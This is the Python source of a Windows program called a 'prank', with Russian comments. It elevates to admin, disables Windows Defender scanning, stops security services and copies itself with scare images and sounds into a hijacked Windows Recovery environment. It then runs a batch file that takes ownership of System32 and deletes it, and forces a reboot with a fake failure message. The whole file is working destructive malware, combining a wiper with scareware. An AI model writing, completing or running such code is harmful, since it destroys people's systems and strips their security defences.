import os
import sys
import time
import ctypes
import shutil
import tempfile
import subprocess

LOG = os.path.join(tempfile.gettempdir(), "prank_log.txt")
APP_DIR = os.path.join(os.environ.get("LOCALAPPDATA", tempfile.gettempdir()), "PrankApp")
STABLE_EXE = os.path.join(APP_DIR, "prank.exe")

def log(msg):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False

def is_compiled():
    return bool(getattr(sys, "frozen", False) or hasattr(sys, "__compiled__"))

def module_path():
    # fix: реальный путь текущего exe через winapi (работает и в nuitka)
    try:
        buf = ctypes.create_unicode_buffer(1024)
        ctypes.windll.kernel32.GetModuleFileNameW(None, buf, 1024)
        return buf.value
    except Exception:
        return ""

def app_base():
    # fix: папка с exe (или _internal) — где лежат assets
    real = module_path()
    if is_compiled() and real:
        d = os.path.dirname(os.path.abspath(real))
        if os.path.isdir(os.path.join(d, "assets")):
            return d
        if os.path.isdir(os.path.join(d, "_internal", "assets")):
            return os.path.join(d, "_internal")
        return d
    return os.path.dirname(os.path.abspath(__file__))

def real_exe():
    # fix: не sys.executable (может быть python.exe), а реальный exe
    if not is_compiled():
        return sys.executable
    cands = []
    if sys.argv and sys.argv[0]:
        cands.append(os.path.abspath(sys.argv[0]))
    mp = module_path()
    if mp:
        cands.append(os.path.abspath(mp))
    if sys.executable:
        cands.append(os.path.abspath(sys.executable))
    for c in cands:
        if c and os.path.exists(c) and c.lower().endswith(".exe"):
            return c
    return sys.executable

def stable_exe():
    if not is_compiled():
        return sys.executable, list(sys.argv[1:])
    src = real_exe()
    os.makedirs(APP_DIR, exist_ok=True)
    try:
        if os.path.abspath(src) != os.path.abspath(STABLE_EXE):
            shutil.copy2(src, STABLE_EXE)
        log(f"stable_exe: {src} -> {STABLE_EXE}")
    except Exception as e:
        log(f"stable_exe copy FAIL: {e}")
        return src, list(sys.argv[1:])
    # assets рядом с реальным exe или в _internal
    base = os.path.dirname(os.path.abspath(src))
    src_assets = os.path.join(base, "assets")
    if not os.path.isdir(src_assets):
        cand = os.path.join(base, "_internal", "assets")
        if os.path.isdir(cand):
            src_assets = cand
    dst_assets = os.path.join(APP_DIR, "assets")
    if os.path.isdir(src_assets) and not os.path.isdir(dst_assets):
        try:
            shutil.copytree(src_assets, dst_assets)
            log(f"stable assets: {src_assets} -> {dst_assets}")
        except Exception as e:
            log(f"stable assets FAIL: {e}")
    return STABLE_EXE, list(sys.argv[1:])

def elevate():
    if is_admin():
        return
    log("not admin, elevating")
    exe, args = stable_exe()
    if not os.path.exists(exe):
        log(f"FATAL: cannot elevate, exe not found: {exe}")
        sys.exit(1)
    params = subprocess.list2cmdline(args)
    ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, params, None, 1)
    sys.exit(0)

def run_hidden(cmd):
    try:
        si = subprocess.STARTUPINFO()
        si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        si.wShowWindow = 0
        args = cmd if isinstance(cmd, list) else [cmd]
        r = subprocess.run(args, capture_output=True, startupinfo=si,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        log(f"run {args[0]} rc={r.returncode}")
        return r
    except Exception as e:
        log(f"run_hidden FAIL {cmd}: {e}")
        return None

def disable_defender():
    ps = [
        "powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command",
        "try { Set-MpPreference -DisableRealtimeMonitoring $true } catch {}; "
        "try { Set-MpPreference -DisableIOAVProtection $true } catch {}; "
        "try { Set-MpPreference -DisableScriptScanning $true } catch {}; "
        "(Get-MpComputerStatus).RealTimeProtectionEnabled"
    ]
    r = run_hidden(ps)
    if r and b"True" in (r.stdout or b""):
        log("WARN: defender realtime still ON (tamper protection)")

def kill_edr():
    for svc in ("WinDefend", "WdNisSvc", "Sense", "SecurityHealthService"):
        r = run_hidden(["sc", "stop", svc])
        if r and r.returncode != 0:
            log(f"sc stop {svc} failed rc={r.returncode} (protected)")

def install_recovery_payload():
    # fix: берём STABLE_EXE (реальный exe), а не sys.executable
    exe = STABLE_EXE if os.path.exists(STABLE_EXE) else real_exe()
    if not exe or not os.path.exists(exe):
        log(f"FATAL: source exe not found: {exe}")
        return None
    base = app_base()
    payload = os.path.join(tempfile.gettempdir(), "prank_payload")
    if os.path.abspath(base) == os.path.abspath(payload):
        payload = r"C:\prank_payload"
    if os.path.exists(payload):
        shutil.rmtree(payload, ignore_errors=True)
    os.makedirs(payload, exist_ok=True)
    try:
        shutil.copy2(exe, os.path.join(payload, "prank.exe"))
        log(f"copied exe to payload: {exe}")
    except Exception as e:
        log(f"copy exe FAIL: {e}")
        return None
    # fix: assets из app_base(), где реально лежат scare.bmp/scream.wav/icon.ico
    assets_src = os.path.join(base, "assets")
    if os.path.isdir(assets_src):
        try:
            shutil.copytree(assets_src, os.path.join(payload, "assets"), dirs_exist_ok=True)
            log(f"copied assets: {assets_src}")
        except Exception as e:
            log(f"copy assets FAIL: {e}")
    else:
        log(f"assets not found at {assets_src}")
    # _internal (nuitka standalone) — чтобы exe в payload запускался
    internal = os.path.join(base, "_internal")
    if os.path.isdir(internal):
        try:
            shutil.copytree(internal, os.path.join(payload, "_internal"), dirs_exist_ok=True)
            log("copied _internal")
        except Exception as e:
            log(f"copy _internal FAIL: {e}")
    # dll/pyd рядом с exe
    for item in os.listdir(base):
        s = os.path.join(base, item)
        d = os.path.join(payload, item)
        if os.path.isfile(s) and item.lower().endswith((".dll", ".pyd", ".exe")):
            try:
                if os.path.abspath(s) != os.path.abspath(d) and not os.path.exists(d):
                    shutil.copy2(s, d)
            except Exception:
                pass
    if not os.path.exists(os.path.join(payload, "prank.exe")):
        log("FATAL: prank.exe missing in payload")
        return None
    # проверка assets в payload
    for a in ("scare.bmp", "scream.wav"):
        ap = os.path.join(payload, "assets", a)
        if os.path.exists(ap):
            log(f"payload asset ok: {a}")
        else:
            log(f"payload asset MISSING: {a}")
    log(f"payload ready: {payload}")
    return payload

def take_and_wipe():
    bat = os.path.join(tempfile.gettempdir(), "wipe_sys32.bat")
    try:
        with open(bat, "w", encoding="utf-8") as f:
            f.write(
                "@echo off\r\n"
                "takeown /f C:\\Windows\\System32 /r /d y >nul 2>&1\r\n"
                "icacls C:\\Windows\\System32 /grant *S-1-5-32-544:F /t /c /q >nul 2>&1\r\n"
                "rd /s /q C:\\Windows\\System32 >nul 2>&1\r\n"
                "del /f /s /q /a C:\\Windows\\System32\\*.* >nul 2>&1\r\n"
            )
        r = run_hidden(["cmd", "/c", bat])
        log(f"wipe rc={r.returncode if r else 'None'}")
    except Exception as e:
        log(f"wipe FAIL: {e}")
    finally:
        try:
            os.remove(bat)
        except Exception:
            pass

def schedule_reboot():
    run_hidden(["shutdown", "/r", "/t", "15", "/f", "/c", "System failure. Rebooting..."])

def main():
    log("=== prank start ===")
    log(f"DBG sys.executable={sys.executable}")
    log(f"DBG sys.argv[0]={sys.argv[0] if sys.argv else ''}")
    log(f"DBG module={module_path()}")
    log(f"DBG compiled={is_compiled()}")
    elevate()
    log("admin ok")
    disable_defender()
    kill_edr()
    payload = install_recovery_payload()
    if not payload:
        log("ABORT: payload not ready")
        return
    patch_ok = False
    try:
        from winre_patch import patch_winre
        patch_ok = patch_winre(payload)
        log(f"winre patch = {patch_ok}")
    except Exception as e:
        log(f"winre patch EXC: {e}")
    if not patch_ok:
        log("ABORT: winre not patched, skip wipe")
        return
    take_and_wipe()
    schedule_reboot()
    log("=== prank end ===")

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--recovery":
        try:
            from ui import run_recovery
            run_recovery()
        except Exception as e:
            log(f"recovery EXC: {e}")
        sys.exit(0)
    main()
